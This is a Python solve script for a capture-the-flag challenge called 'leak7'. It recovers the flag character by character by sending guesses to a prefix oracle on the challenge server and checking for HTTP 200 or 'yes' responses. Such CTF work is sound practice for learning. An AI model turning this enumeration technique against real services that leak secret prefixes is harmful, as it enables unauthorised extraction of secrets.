#!/usr/bin/env python3
# leak7: prefix oracle. The server says "yes" (200) when the flag starts with our guess.
# Usage: python3 solve.py
import string
import requests

URL = "http://leak7.chal.deti:8016/oracle"   # oracle endpoint
PARAM = "prefix"                              # name of the form field (check F12 -> Network)
CHARSET = string.ascii_lowercase + string.digits + "_}"   # add string.ascii_uppercase / "-" if stuck

def is_yes(guess):
    r = requests.get(URL, params={PARAM: guess})          # POST form? -> requests.post(URL, data={PARAM: guess})
    return r.status_code == 200                           # or: return "yes" in r.text.lower()

flag = "flag{"
while not flag.endswith("}"):
    for c in CHARSET:
        if is_yes(flag + c):
            flag += c
            print(flag)
            break
    else:                                                 # no char worked
        print("stuck at:", flag, "-> widen CHARSET or check the oracle")
        break

print("FLAG:", flag)
